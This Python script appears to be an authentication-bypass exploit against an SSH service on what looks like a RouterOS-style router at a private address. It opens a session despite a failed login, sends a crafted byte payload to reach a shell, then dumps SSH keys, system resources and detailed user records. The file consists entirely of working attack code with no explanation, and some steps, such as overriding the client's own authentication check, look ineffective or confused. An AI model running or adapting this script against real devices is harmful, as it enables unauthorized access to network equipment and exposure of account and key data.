import socket,time,re,paramiko,sys
HOST,PORT="10.5.0.1",2222
identity=b"0"; mask=b"4294967295"; veof=b"\x04"
def conn():
    s=socket.create_connection((HOST,PORT),timeout=10)
    t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
    t.completion_event=None; t.start_client(timeout=10)
    try: t.auth_password("-2","x")
    except Exception: pass
    t.renegotiate_keys()
    try: t.is_authenticated=lambda:True
    except: pass
    chan=t.open_session(timeout=10); chan.get_pty(term="vt100",width=120,height=40)
    chan.invoke_shell(); time.sleep(0.6)
    chan.send(identity+b"\x00"+mask+b"\x00"+veof+veof)
    buf=b""; end=time.time()+12
    while time.time()<end:
        if chan.recv_ready():
            buf+=chan.recv(65536)
            if b"\x1b[6n" in buf: chan.send(b"\x1b[24;80R"); buf=buf.replace(b"\x1b[6n",b"",1)
            if b"] >" in buf: break
        time.sleep(0.02)
    return t,chan
def run(chan,cmd,settle=0.8):
    chan.send(cmd.encode()+b"\r"); b=b""; end=time.time()+8
    while time.time()<end:
        if chan.recv_ready():
            b+=chan.recv(65536)
            if b"] >" in b: break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready(): b+=chan.recv(65536)
    return re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ","",b.decode(errors="replace"))
t,chan=conn()
for cmd in ["/user ssh-keys print","/system resource print","/user print detail"]:
    print("\n===== ",cmd," =====")
    print(run(chan,cmd)[:1800])
print("\n===== /user ssh-keys import (usage only, read) =====")
print(run(chan,"/user ssh-keys import ?")[:900])
t.close()
